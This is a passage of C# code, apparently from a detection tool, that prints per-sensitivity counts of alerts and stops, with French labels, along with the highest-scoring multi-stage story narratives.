        foreach (var (name, malicious, suspicious) in Sensitivities)
        {
            var acted = verdicts.Select(v => (v, d: StoryJudge.Decide(v, malicious, suspicious))).Where(x => x.d.Level > 0)
                .GroupBy(x => x.v.Story).Select(g => g.MaxBy(x => x.d.Score)).ToList();
            Console.WriteLine($"  Sensibilité {name} : {acted.Count(a => a.d.Level == 1)} alerte(s), {acted.Count(a => a.d.Level == 2)} arrêt(s)");
            foreach (var a in acted.Take(10))
            {
                Console.WriteLine($"    {a.d.Score,3}  {a.v.Narrative}");
            }
        }

        var multi = verdicts.Where(v => v.Stages.Count >= 2).GroupBy(v => v.Story).Select(g => g.MaxBy(v => v.Score)!).OrderByDescending(v => v.Score).Take(10).ToList();
        if (multi.Count > 0)
        {
            Console.WriteLine("  Familles à plusieurs étapes (les plus hautes) :");
            foreach (var v in multi)
            {
                Console.WriteLine($"    {v.Score,3}  {v.Narrative}");
            }
        }
    }
}
